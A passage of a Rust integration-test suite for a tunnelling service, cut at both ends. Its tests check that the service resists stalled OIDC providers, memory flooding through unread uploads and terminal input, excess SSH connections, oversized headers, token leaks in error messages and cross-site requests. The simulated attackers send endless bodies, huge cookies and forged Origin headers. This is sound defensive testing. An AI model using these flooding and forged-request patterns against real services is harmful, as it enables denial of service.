    let (idp, idp2, idp3) = (common::FakeOidc::start().await, common::FakeOidc::start().await, common::FakeOidc::start().await);
    for (p, id) in [(&idp, "idp"), (&idp2, "idp2"), (&idp3, "idp3")] {
        add_provider(&env, &cast.root.cookie, p, id, &["link_by_email"]).await;
    }
    *idp2.person.lock().unwrap() = common::OidcPerson::new("bob-sub", &cast.bob.email);
    assert!(oidc_sign_in(&env, "idp2").await.cookie.is_some(), "the control: idp2 signs Bob in before");
    let hold = std::sync::Arc::new(tokio::sync::Semaphore::new(0));
    let mut pending = Vec::new();
    for (p, id) in [(&idp, "idp"), (&idp3, "idp3")] {
        let mut stalled = common::OidcPerson::new("mallory-sub", &cast.mallory.email);
        stalled.hold_token = Some(hold.clone());
        *p.person.lock().unwrap() = stalled;
        for _ in 0..16 {
            let start = env.ui(&format!("/auth/oidc/{id}"), None, None).await;
            let attempt = start.cookie.clone().expect("attempt cookie");
            let (_, back) = plain_get(start.location.as_deref().unwrap()).await;
            let callback = back.strip_prefix(&format!("https://{}:{}", env.mgmt_host, env.mgmt_port)).expect("back to the management host").to_string();
            pending.push((callback, attempt));
        }
    }
    let callbacks = futures_util::future::join_all(pending.iter().map(|(callback, attempt)| env.ui(callback, Some(attempt), None)));
    let probe = async {
        let until = std::time::Instant::now() + Duration::from_secs(10);
        while idp.token_requests.load(SeqCst) < 5000 || idp3.token_requests.load(SeqCst) < 5000 {
            assert!(std::time::Instant::now() < until, "the control: sign-ins didn't wait at both providers ({}, {})", idp.token_requests.load(SeqCst) / 1000, idp3.token_requests.load(SeqCst) / 1000);
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        tokio::time::sleep(Duration::from_millis(500)).await;
        let waiting = (idp.token_requests.load(SeqCst) / 1000, idp3.token_requests.load(SeqCst) / 1000);
        let t = std::time::Instant::now();
        let during = tokio::time::timeout(Duration::from_secs(10), oidc_sign_in(&env, "idp2")).await;
        let took = t.elapsed();
        hold.add_permits(64);
        (waiting, during, took)
    };
    let (_, (waiting, during, took)) = tokio::join!(callbacks, probe);
    let after = oidc_sign_in(&env, "idp2").await;
    let what = match &during {
        Ok(r) => format!("{} {} cookie: {}; page: {:?}", r.status, r.location.as_deref().unwrap_or(""), r.cookie.is_some(), visible_text(&r.html).chars().take(300).collect::<String>()),
        Err(_) => "no answer within 10 s".into(),
    };
    println!("SEC-081's rest: {} and {} sign-ins waiting at idp and idp3; Bob through idp2 during: {what} after {took:?}; once they answer: cookie {}", waiting.0, waiting.1, after.cookie.is_some());
    assert!(after.cookie.is_some(), "the control: idp2 signs Bob in once the stalled providers answer");
    assert!(during.is_ok_and(|r| r.cookie.is_some()), "Bob's sign-in through idp2 failed while {} and {} sign-ins waited at two other providers: {what}", waiting.0, waiting.1);
    assert_eq!(waiting, (5, 5), "each stalled provider holds its share of the exchanges, a third of 16");
}

/// LR-34, ISO-Q3 (the agent's side), `CLAUDE.md` "The agent stays small". A writable terminal's
/// input waits in a queue of 256 messages of up to 1 MiB (`agent/shell/session.rs`) for a program
/// that may never read it. Someone with the terminal's key sends 320 messages of 1 MiB to a program
/// that never reads (`sleep`): the agent's resident size is printed before, after, and 5 s after
/// the session closes, and must grow by at most the queue's 256 MiB plus 64 MiB for the rest. The
/// control: the program started for that key.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_writable_terminals_unread_input_holds_at_most_its_queue_in_the_agent() {
    use futures_util::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::{Message, client::IntoClientRequest};
    let env = Env::new(Tls::DevCa).await;
    env.login().await;
    let rw = env.cli_json(&["add", "--shell", "--write", "--public", "--name", "rw", "--json", "--", common::os::sh(), "-c", "echo STARTED; exec sleep 600"]).await;
    let key = rw["share_url"].as_str().and_then(|u| u.split_once("#k=")).map(|(_, k)| k.to_string()).expect("a key");
    let host = format!("rw.{BASE}");
    let pid = env.agent_pid().expect("the agent's pid");
    let before = resident_kib(pid);
    let tls = env.connect(&host, env.https_port).await;
    let mut req = format!("wss://{host}/ws").into_client_request().unwrap();
    req.headers_mut().insert("origin", format!("https://{host}").parse().unwrap());
    let (mut ws, _) = tokio_tungstenite::client_async(req, tls).await.expect("terminal handshake");
    ws.send(Message::text(json!({ "type": "hello", "key": key, "cols": 100, "rows": 30 }).to_string())).await.unwrap();
    let mut out = String::new();
    let until = tokio::time::Instant::now() + Duration::from_secs(10);
    while !out.contains("STARTED") {
        match tokio::time::timeout_at(until, ws.next()).await {
            Ok(Some(Ok(Message::Binary(b)))) => out.push_str(&String::from_utf8_lossy(&b)),
            Ok(Some(Ok(_))) => {}
            other => panic!("the control: the program starts for the key: {other:?} {out:?}"),
        }
    }
    let chunk = bytes::Bytes::from(vec![b'a'; (1 << 20) - 64]);
    let mut sent = 0;
    for _ in 0..320 {
        if tokio::time::timeout(Duration::from_secs(10), ws.send(Message::Binary(chunk.clone()))).await.is_ok_and(|r| r.is_ok()) {
            sent += 1;
        } else {
            break;
        }
    }
    // Until the agent has taken in what it will (no growth for 2 s, at most 60 s).
    let until = std::time::Instant::now() + Duration::from_secs(60);
    let (mut last, mut still) = (0, 0);
    while still < 4 && std::time::Instant::now() < until {
        tokio::time::sleep(Duration::from_millis(500)).await;
        let now = resident_kib(pid);
        still = if now.abs_diff(last) < 1024 { still + 1 } else { 0 };
        last = now;
    }
    let after = resident_kib(pid);
    let _ = ws.close(None).await;
    drop(ws);
    tokio::time::sleep(Duration::from_secs(5)).await;
    let closed = resident_kib(pid);
    let grown = after.saturating_sub(before) >> 10;
    println!("LR-34: agent RSS {} MiB before, {} MiB with {sent} MiB of unread input sent ({grown} MiB more), {} MiB 5 s after the session closed", before >> 10, after >> 10, closed >> 10);
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(grown <= 320, "a writable terminal's unread input made the agent hold {grown} MiB more");
}

/// LR-32 (T05 review U-1), ISO-R2. A shell tunnel added again with another command serves only the
/// new one, though the server keeps HTTP connections to the agent open between requests and the
/// agent doesn't end a shell tunnel's kept connection when its settings change: after pages are
/// fetched (so a kept connection exists) and the tunnel is removed and added again, a terminal opened on it
/// runs the new command, never the old. The control: before, it runs the old one.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_shell_tunnel_added_again_never_opens_its_old_terminal() {
    let env = Env::new(Tls::DevCa).await;
    env.login().await;
    let host = format!("sh.{BASE}");
    env.cli_json(&["add", "--shell", "--public", "--name", "sh", "--json", "--", common::os::sh(), "-c", "echo OLD-PROGRAM; exec sleep 30"]).await;
    let (out, _) = web_terminal(&env, &host, None, "OLD-PROGRAM").await;
    assert!(out.contains("OLD-PROGRAM"), "the control: the old command runs before: {out:?}");
    for _ in 0..4 {
        assert_eq!(env.get_public(&host, "/").await.0, StatusCode::OK, "the control: the page loads");
    }
    // The same name can't be added with other settings while it's there: removed, then added.
    env.cli_ok(&["remove", "sh"]).await;
    let again = env.cli(&["add", "--shell", "--public", "--name", "sh", "--json", "--", common::os::sh(), "-c", "echo NEW-PROGRAM; exec sleep 30"]).await;
    assert!(again.status.success(), "{again:?}");
    let mut wrong = Vec::new();
    for i in 0..4 {
        assert_eq!(env.get_public(&host, "/").await.0, StatusCode::OK, "the page loads after");
        let (out, _) = web_terminal(&env, &host, None, "PROGRAM").await;
        if out.contains("OLD-PROGRAM") || !out.contains("NEW-PROGRAM") {
            wrong.push(format!("terminal {i} after adding it again: {out:?}"));
        }
    }
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A load balancer stand-in on loopback in front of `to`: each connection it accepts is passed on
/// with a PROXY v1 header naming the next of `clients` (round and round).
async fn proxy_relay(to: u16, clients: Vec<String>) -> u16 {
    use tokio::io::AsyncWriteExt;
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = l.local_addr().unwrap().port();
    tokio::spawn(async move {
        let mut n = 0usize;
        while let Ok((mut inbound, _)) = l.accept().await {
            let client = clients[n % clients.len()].clone();
            n += 1;
            tokio::spawn(async move {
                let Ok(mut out) = tokio::net::TcpStream::connect(("127.0.0.1", to)).await else { return };
                let (family, at) = if client.contains(':') { ("TCP6", "::1") } else { ("TCP4", "127.0.0.1") };
                if out.write_all(format!("PROXY {family} {client} {at} 40000 {to}\r\n").as_bytes()).await.is_ok() {
                    let _ = tokio::io::copy_bidirectional(&mut inbound, &mut out).await;
                }
            });
        }
    });
    port
}

/// ISO-Q1 (the SSH gateway's authenticated connections; T04 tested those waiting to authenticate).
/// Behind a load balancer the server trusts, one client holds at most `max_connections_per_client`
/// (32) authenticated gateway connections, one IPv6 /64 counts as one client, and another client
/// still gets a shell. Carol, from one IPv4 address and then from 34 addresses of one /64, holds
/// 34 `ssh box` sessions each time. The controls: the first ones get a shell.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_client_holds_at_most_its_share_of_authenticated_gateway_connections() {
    let Some(w) = w4(None, "", "proxy_protocol = true\n", "").await else { return };
    let mut wrong = Vec::new();
    let client_via = |port: u16, tag: &str| {
        let text = std::fs::read_to_string(&w.carol_ssh.config).unwrap().replace(&format!("Port {}\n", w.gateway), &format!("Port {port}\n"));
        let config = w.env.root.join(format!("carol_{tag}_config"));
        std::fs::write(&config, text).unwrap();
        common::SshClient { config, public: w.carol_ssh.public.clone() }
    };
    let mut held = Vec::new();
    for (k, (who, clients)) in [("one IPv4 address", vec!["203.0.113.20".to_string()]), ("one IPv6 /64", (1..=34).map(|i| format!("2001:db8:5:6::{i:x}")).collect())].into_iter().enumerate() {
        let relay = proxy_relay(w.gateway, clients).await;
        let carol = client_via(relay, &format!("eve{k}"));
        let mut shells = 0;
        for _ in 0..34 {
            match ssh_held(&carol, "box").await {
                Ok(child) => {
                    shells += 1;
                    held.push(child);
                }
                Err(_) => break,
            }
        }
        println!("gateway: {who}: {shells} authenticated sessions held");
        if shells == 0 {
            wrong.push(format!("the control: {who} got no shell at all"));
        } else if shells > 32 {
            wrong.push(format!("{who} holds {shells} authenticated gateway connections"));
        }
        let other = client_via(proxy_relay(w.gateway, vec!["198.51.100.20".into()]).await, &format!("other{k}"));
        match ssh_held(&other, "box").await {
            Ok(child) => held.push(child),
            Err(e) => wrong.push(format!("with {who} holding its share, another client got no shell: {e}")),
        }
    }
    for mut c in held {
        let _ = c.kill().await;
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-085, T08-R-3 (the agent's side): an agent token of digits written without quotes in
/// `config.json`, a number where a string belongs, must not be printed in the error a command
/// shows. Through the real entry point: `magicpipes add 8080 --json` with that home. Control: the
/// command fails with `config_error` and names the file.
#[tokio::test]
async fn a_config_json_error_does_not_quote_a_token_written_as_a_number() {
    let home = scratch("cfgnum");
    let config = home.join("config.json");
    std::fs::write(&config, r#"{"server":"https://m.t.test:8443","agent_id":"ag_1","agent_token":83920174,"base_domain":"t.test"}"#).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&home, std::fs::Permissions::from_mode(0o700)).unwrap();
        std::fs::set_permissions(&config, std::fs::Permissions::from_mode(0o600)).unwrap();
    }
    let mut out = tokio::process::Command::new(common::bin("magicpipes"));
    out.args(["add", "8080", "--json"])
        .env("MAGICPIPES_HOME", &home)
        .env("MAGICPIPES_SOCKET", common::os::socket(&home.join("a.sock")))
        .env_remove("MAGICPIPES_TOKEN")
        .stdin(std::process::Stdio::null())
        .kill_on_drop(true);
    let out = tokio::time::timeout(Duration::from_secs(30), common::finished(&mut out)).await.expect("the command ends").unwrap();
    let printed = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    let _ = std::fs::remove_dir_all(&home);
    assert!(!out.status.success() && printed.contains("config_error") && printed.contains("config.json"), "control: it fails, saying which file: {printed}");
    assert!(!printed.contains("83920174"), "the error quotes the token:\n{printed}");
}

/// LR-49, SEC-082, EXC-22, ISO-Q3: [`one_agent_connection_makes_the_server_hold_no_more_than_its_receive_window`]
/// in the directions it leaves out. Mallory's machine, one connection, serves a public tunnel whose
/// application answers each head at once and never reads a body ([`deaf_app`]; with `app_writes`,
/// it also sends without end). Eve opens 224 requests from four addresses, each a `POST` with a
/// body that never ends, written as fast as the server takes it, and reads nothing. Once nothing
/// moves for 3 s, the server's growth in resident size, in MiB. Prints the numbers.
async fn what_one_connection_holds_with_uploads(app_writes: bool) -> u64 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (port, written, _) = deaf_app(app_writes).await;
    let agent = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::instance("mmmmmmmmmmmmmmmmmmmmmmmm")).await.unwrap();
    let t = info(agent.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("sink") })).await);
    agent.serve(&t.id, port);
    agent.cert_ready(&t.hostname).await;
    let p = env.https_port;
    {
        // The control: a visitor gets the head.
        let mut tls = env.connect(&t.hostname, p).await;
        tls.write_all(format!("GET / HTTP/1.1\r\nHost: {}:{p}\r\nX-Forwarded-For: 198.51.100.30\r\n\r\n", t.hostname).as_bytes()).await.unwrap();
        let mut buf = vec![0u8; 4096];
        let n = tokio::time::timeout(Duration::from_secs(10), tls.read(&mut buf)).await.expect("an answer").unwrap();
        assert!(buf[..n].starts_with(b"HTTP/1.1 200"), "the control: the application answers: {:?}", String::from_utf8_lossy(&buf[..n]));
    }
    tokio::time::sleep(Duration::from_secs(1)).await;
    let pid = env.server_pid().expect("the server's pid");
    let before = resident_kib(pid);
    let uploaded = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(0));
    let mut held = Vec::new();
    for c in 1..=4 {
        for _ in 0..56 {
            let mut tls = env.connect(&t.hostname, p).await;
            let head = format!("POST / HTTP/1.1\r\nHost: {}:{p}\r\nX-Forwarded-For: 203.0.113.{c}\r\nContent-Length: 1000000000000\r\n\r\n", t.hostname);
            tls.write_all(head.as_bytes()).await.unwrap();
            let up = uploaded.clone();
            held.push(tokio::spawn(async move {
                let chunk = vec![b'u'; 64 * 1024];
                while tls.write_all(&chunk).await.is_ok() {
                    up.fetch_add(chunk.len() as u64, std::sync::atomic::Ordering::Relaxed);
                }
            }));
        }
    }
    let until = std::time::Instant::now() + Duration::from_secs(60);
    while agent.opened(&t.id) < 200 && std::time::Instant::now() < until {
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    if agent.opened(&t.id) < 200 {
        // Say whether the session still carries control traffic while it is this full.
        let started = std::time::Instant::now();
        let ping = tokio::time::timeout(Duration::from_secs(20), agent.try_rpc(&Rpc::Ping)).await;
        if let Ok(to) = std::env::var("MP_KEEP_SERVER_LOG") {
            let _ = std::fs::write(to, env.server_log());
        }
        panic!(
            "the control: Eve's 224 requests opened only {} streams in 60 s; a ping from the agent then: {:?} after {:?}\nthe server's log on sessions:\n{}",
            agent.opened(&t.id),
            ping.map(|r| r.map(|_| "answered").map_err(|e| e.to_string())),
            started.elapsed(),
            env.server_log().lines().filter(|l| l.contains("session") || l.contains("agent") || l.contains("WARN")).collect::<Vec<_>>().join("\n")
        );
    }
    // Until neither side can write more: no progress for 3 s (at most 120 s).
    let until = std::time::Instant::now() + Duration::from_secs(120);
    let (mut last, mut still) = ((0, 0), 0);
    while still < 6 && std::time::Instant::now() < until {
        tokio::time::sleep(Duration::from_millis(500)).await;
        let now = (written.load(std::sync::atomic::Ordering::Relaxed), uploaded.load(std::sync::atomic::Ordering::Relaxed));
        still = if now == last { still + 1 } else { 0 };
        last = now;
    }
    let after = resident_kib(pid);
    let grown = after.saturating_sub(before) >> 10;
    println!(
        "LR-49 (application {}): server RSS {} MiB before, {} MiB after ({grown} MiB more); Eve uploaded {} MiB, the application wrote {} MiB; {} streams opened; settled: {}",
        if app_writes { "writes without end" } else { "writes nothing" },
        before >> 10,
        after >> 10,
        last.1 >> 20,
        last.0 >> 20,
        agent.opened(&t.id),
        still >= 6
    );
    for h in held {
        h.abort();
    }
    grown
}

/// LR-49, SEC-082, ISO-Q3: uploads into an application that never reads them hold no more than the
/// documented bound, about 184 MiB for one agent connection (ARCHITECTURE.md). A measurement that
/// takes the machine's memory for a minute, so it runs alone (`--ignored`), three times, and
/// TESTS.md reports the largest growth.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "LR-49: a measurement that floods the machine, run alone with --ignored"]
async fn uploads_nobody_reads_hold_no_more_than_the_documented_bound() {
    let grown = what_one_connection_holds_with_uploads(false).await;
    assert!(grown <= 184, "uploads nobody reads made the server hold {grown} MiB more (about 184 MiB documented)");
}

/// LR-49, SEC-082, ISO-Q3: as [`uploads_nobody_reads_hold_no_more_than_the_documented_bound`], with
/// every buffer filled: Eve uploads without end and reads nothing; the application never reads and
/// sends without end.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "LR-49: a measurement that floods the machine, run alone with --ignored"]
async fn every_buffer_full_holds_no_more_than_the_documented_bound() {
    let grown = what_one_connection_holds_with_uploads(true).await;
    assert!(grown <= 184, "both directions full made the server hold {grown} MiB more (about 184 MiB documented)");
}

/// The status line's code for `GET path` to `host` on `port` with a `Cookie` header of `kib` KiB
/// (within 10 s); `None` if the connection closed without one.
///
/// It reads while it writes. hyper answers 431 and closes as soon as its buffer is full, while the
/// rest of the head is still on its way; closing with bytes unread resets the connection, so the
/// write fails, but the answer that came before the reset can still be read. A client that waits
/// for its write to finish before reading takes that failure for the answer, as this one did in CI.
async fn status_with_cookie_of(env: &Env, host: &str, port: u16, path: &str, kib: usize) -> Option<u16> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let tls = env.connect(host, port).await;
    let cookie = format!("c={}", "a".repeat(kib * 1024 - 2));
    let req = format!("GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\nX-Forwarded-For: {}\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n", fresh_client());
    let (mut r, mut w) = tokio::io::split(tls);
    let writing = tokio::spawn(async move {
        let _ = w.write_all(req.as_bytes()).await;
        w
    });
    let read = async {
        let mut head = Vec::new();
        let mut buf = [0u8; 32];
        while head.len() < 12 {
            match r.read(&mut buf).await {
                Ok(0) | Err(_) => break,
                Ok(n) => head.extend_from_slice(&buf[..n]),
            }
        }
        head
    };
    let head = tokio::time::timeout(Duration::from_secs(10), read).await;
    writing.abort();
    std::str::from_utf8(&head.ok()?).ok()?.strip_prefix("HTTP/1.1 ")?.get(..3)?.parse().ok()
}

/// SEC-084, EXC-13, ISO-B4: where the limit for a request's head is: hyper's `max_buf_size`, 64 KiB
/// (`listen.rs` `CONN_BUFFER`). hyper refuses a head that is still incomplete once its buffer holds
/// 64 KiB, but one read may take the buffer from just under that to just under 128 KiB (its spare
/// capacity, `Buffered::parse` and `poll_read_from_io` in hyper's `proto/h1/io.rs`). So a head of up
/// to 64 KiB is always served, one of 128 KiB or more is always refused, and in between it depends on
/// how the bytes arrive: 100 KiB was served on a fast loopback and refused (431) in CI. This asserts
/// 60 KiB served and 128 KiB answered 431 by both the management host and a tunnel, and that the
/// tunnel's application saw only the request within the limit. EXC-13's dependable edge is then
/// about 16 cookies of 4 KiB set for the base domain by any tunnel's page.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_requests_head_may_carry_60_kib_of_cookies_and_not_128() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("crumbs").await;
    let agent = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::instance("mmmmmmmmmmmmmmmmmmmmmmmm")).await.unwrap();
    let t = info(agent.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("crumbs") })).await);
    agent.serve(&t.id, app.port);
    agent.cert_ready(&t.hostname).await;
    let before = app.hits();
    let mut wrong = Vec::new();
    for (side, host, port, path) in [("the management host", env.mgmt_host.clone(), env.mgmt_port, "/login"), ("a tunnel", t.hostname.clone(), env.https_port, "/")] {
        let within = status_with_cookie_of(&env, &host, port, path, 60).await;
        if within != Some(200) {
            wrong.push(format!("{side}: 60 KiB of cookies got {within:?}, not 200"));
        }
        let over = status_with_cookie_of(&env, &host, port, path, 128).await;
        if over != Some(431) {
            wrong.push(format!("{side}: 128 KiB of cookies got {over:?}, not 431"));
        }
    }
    if app.hits() - before != 1 {
        wrong.push(format!("the application saw {} requests; only the one within the limit should have reached it", app.hits() - before));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// An application that answers every request with `kib` KiB of `Set-Cookie` headers (4 KiB each)
/// and a short body: its port.
async fn cookie_heavy_app(kib: usize) -> u16 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = l.local_addr().unwrap().port();
    tokio::spawn(async move {
        while let Ok((mut c, _)) = l.accept().await {
            tokio::spawn(async move {
                let mut head = Vec::new();
                let mut buf = [0u8; 4096];
                while !head.windows(4).any(|x| x == b"\r\n\r\n") && head.len() < 1 << 20 {
                    match c.read(&mut buf).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => head.extend_from_slice(&buf[..n]),
                    }
                }
                let mut resp = String::from("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n");
                for i in 0..kib / 4 {
                    resp.push_str(&format!("Set-Cookie: c{i}={}; Path=/\r\n", "b".repeat(4000)));
                }
                resp.push_str("\r\nok");
                let _ = c.write_all(resp.as_bytes()).await;
                let _ = c.read(&mut buf).await;
            });
        }
    });
    port
}

/// LR-51, SEC-082's side effect: what a visitor gets when an application answers with a large
/// response head (many `Set-Cookie` headers). Records, for 40, 72, 100 and 200 KiB of headers,
/// the status and `x-magicpipes-error` the visitor saw. Asserts the control (40 KiB passes with the
/// application's 200) and that a head too large for the server is reported as an error of the
/// application's (`upstream_error`, 502), never as a 200 with the headers cut.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_applications_response_head_too_large_is_an_upstream_error() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let env = server().await;
    let cast = Cast::new(&env).await;
    let agent = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::instance("mmmmmmmmmmmmmmmmmmmmmmmm")).await.unwrap();
    let mut seen = Vec::new();
    for kib in [40, 72, 100, 200] {
        let port = cookie_heavy_app(kib).await;
        let t = info(agent.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(&format!("heavy{kib}")) })).await);
        agent.serve(&t.id, port);
        agent.cert_ready(&t.hostname).await;
        let p = env.https_port;
        let mut tls = env.connect(&t.hostname, p).await;
        tls.write_all(format!("GET / HTTP/1.1\r\nHost: {}:{p}\r\nX-Forwarded-For: {}\r\nConnection: close\r\n\r\n", t.hostname, fresh_client()).as_bytes()).await.unwrap();
        let mut got = Vec::new();
        let _ = tokio::time::timeout(Duration::from_secs(70), tls.read_to_end(&mut got)).await;
        let text = String::from_utf8_lossy(&got);
        let status = text.get(9..12).unwrap_or("none").to_string();
        let error = text.lines().find_map(|l| l.strip_prefix("x-magicpipes-error: ")).unwrap_or("-").to_string();
        let cookies = text.lines().filter(|l| l.to_ascii_lowercase().starts_with("set-cookie:")).count();
        println!("LR-51: {kib} KiB of Set-Cookie: status {status}, x-magicpipes-error {error}, {cookies} Set-Cookie lines of {}", kib / 4);
        seen.push((kib, status, error, cookies));
    }
    let (_, status, _, cookies) = &seen[0];
    assert!(status == "200" && *cookies == 10, "the control: 40 KiB of headers pass: {seen:?}");
    for (kib, status, error, cookies) in &seen {
        assert!(status == "200" && *cookies == kib / 4 || status == "502" && error == "upstream_error", "{kib} KiB: a cut or unexplained answer: {seen:?}");
    }
}

// ---- T09: SEC-013, the edge rule the owner chose -----------------------------------------------

/// The methods a browser may send to another origin with credentials, and that the edge rule
/// refuses on a private tunnel when a sibling or another site sends them.
const UNSAFE_METHODS: [&str; 4] = ["POST", "PUT", "PATCH", "DELETE"];

/// The SEC-013 stage: Alice's private `wiki` (team:a) and Mallory's public `evil`, each served by
/// an `evil-app` that records what reaches it and switches `/ws...` to a WebSocket, and Carol
/// signed in to `wiki` with her tunnel cookie.
struct EdgeRule {
    _cast: Cast,
    wiki_app: EvilApp,
    evil_app: EvilApp,
    wiki: String,
    evil: String,
    carol: String,
    env: Env,
}

impl EdgeRule {
    async fn new() -> EdgeRule {
        let env = server().await;
        let cast = Cast::new(&env).await;
        let (wiki_app, evil_app) = (EvilApp::start(with_upgrades("wiki")).await, EvilApp::start(with_upgrades("evil")).await);
        let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&wiki_app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
        let evil = hostname(cast.add(&env, &cast.laptop_m, &[&evil_app.port.to_string(), "--name", "evil", "--public"]).await["public_url"].as_str().unwrap());
        let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
        EdgeRule { _cast: cast, wiki_app, evil_app, wiki, evil, carol, env }
    }

    /// The headers a browser adds to a request from a page on `from` (its origin) to `to`, as
    /// `Sec-Fetch-Site` and `Origin`; `mode` is `Sec-Fetch-Mode`.
    fn from(&self, from: &str, site: &str, mode: &str) -> String {
        format!("Origin: https://{from}:{}\r\nSec-Fetch-Site: {site}\r\nSec-Fetch-Mode: {mode}\r\n", self.env.https_port)
    }

    /// Sends `method` (or `WS`, a WebSocket handshake) to `host` with `cookie` (or none) and
    /// `headers`, on a path of its own: the status the client got (none if the connection closed
    /// without one), whether the request reached the application, and the response's first line.
    async fn send(&self, host: &str, cookie: &str, method: &str, headers: &str) -> (Option<u16>, bool, String) {
        static N: AtomicU32 = AtomicU32::new(0);
        let (env, p) = (&self.env, self.env.https_port);
        let n = N.fetch_add(1, Ordering::Relaxed);
        let app = if host == self.wiki { &self.wiki_app } else { &self.evil_app };
        let (path, text) = if method == "WS" {
            let path = format!("/ws/edge-{n}");
            let (_tls, head) = raw_head(env, host, p, upgrade_request(host, p, &path, cookie, headers).as_bytes()).await;
            (path, head)
        } else {
            let path = format!("/edge-{n}");
            let cookie = if cookie.is_empty() { String::new() } else { format!("Cookie: {cookie}\r\n") };
            let body = if method == "DELETE" { "" } else { "a=1" };
            let request = format!(
                "{method} {path} HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie}{headers}Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            (path, raw(env, host, p, request.as_bytes()).await)
        };
        let reached = app.seen().iter().any(|s| s.path == path);
        (statuses(&text).first().copied(), reached, text.lines().next().unwrap_or_default().to_string())
    }

    /// What must reach the application today and once the edge rule is built: on the private
    /// `wiki` with Carol's cookie, every unsafe method and a WebSocket handshake from wiki's own
    /// page (`Sec-Fetch-Site: same-origin` with its `Origin`, or its `Origin` alone) and from a
    /// client that isn't a browser (neither header); a `GET` from a sibling's page (a `fetch` and a
    /// link); and on the public `evil`, everything, including what the rule refuses on `wiki`. Each
    /// as `(what, host, cookie, method, headers)`.
    fn allowed(&self) -> Vec<(String, String, String, &'static str, String)> {
        let (wiki, evil, carol, p) = (&self.wiki, &self.evil, &self.carol, self.env.https_port);
        let own_origin_only = format!("Origin: https://{wiki}:{p}\r\n");
        let mut cases = Vec::new();
        for method in UNSAFE_METHODS.into_iter().chain(["WS"]) {
            for (how, headers) in [
                ("from wiki's own page", self.from(wiki, "same-origin", if method == "WS" { "websocket" } else { "cors" })),
                ("with wiki's own Origin alone", own_origin_only.clone()),
                ("from a client that isn't a browser", String::new()),
            ] {
                cases.push((format!("wiki: {method} {how}"), wiki.clone(), carol.clone(), method, headers));
            }
        }
        cases.push(("wiki: a GET fetch from evil's page".into(), wiki.clone(), carol.clone(), "GET", self.from(evil, "same-site", "cors")));
        cases.push((
            "wiki: a GET link from evil's page".into(),
            wiki.clone(),
            carol.clone(),
            "GET",
            "Sec-Fetch-Site: same-site\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Dest: document\r\n".to_string(),
        ));
        for (what, _, _, method, headers) in self.refused_on(evil, wiki) {
            cases.push((format!("public evil: {what}"), evil.clone(), String::new(), method, headers));
        }
        cases
    }

    /// What the edge rule refuses on a private tunnel `to` with a visitor's cookie: every unsafe
    /// method from a page on the sibling `from` (`fetch`, and a form for `POST`), from another site,
    /// and with the sibling's `Origin` alone; and a WebSocket handshake with the sibling's or
    /// another site's `Origin`.
    fn refused_on(&self, to: &str, from: &str) -> Vec<(String, String, String, &'static str, String)> {
        let p = self.env.https_port;
        let cookie = if to == self.wiki { self.carol.clone() } else { String::new() };
        let mut cases = Vec::new();
        for method in UNSAFE_METHODS {
            let mut sets = vec![
                ("a fetch from a sibling's page", self.from(from, "same-site", "cors")),
                ("a fetch from another site", self.from("evil.example", "cross-site", "cors")),
                ("with a sibling's Origin alone", format!("Origin: https://{from}:{p}\r\n")),
                ("with Sec-Fetch-Site: same-site alone", "Sec-Fetch-Site: same-site\r\n".to_string()),
            ];
            if method == "POST" {
                sets.push(("a form on a sibling's page", self.from(from, "same-site", "navigate")));
                sets.push(("a form on another site", self.from("evil.example", "cross-site", "navigate")));
            }
            for (how, headers) in sets {
                cases.push((format!("{method} {how}"), to.to_string(), cookie.clone(), method, headers));
            }
        }
        for (how, headers) in [
            ("a WebSocket from a sibling's page", self.from(from, "same-site", "websocket")),
            ("a WebSocket with a sibling's Origin alone", format!("Origin: https://{from}:{p}\r\n")),
            ("a WebSocket from another site", self.from("evil.example", "cross-site", "websocket")),
        ] {
            cases.push((how.to_string(), to.to_string(), cookie.clone(), "WS", headers));
        }
        cases
    }

    /// Sends every allowed request: those that got no success (200, or 101 for a WebSocket) or
    /// didn't reach the application.
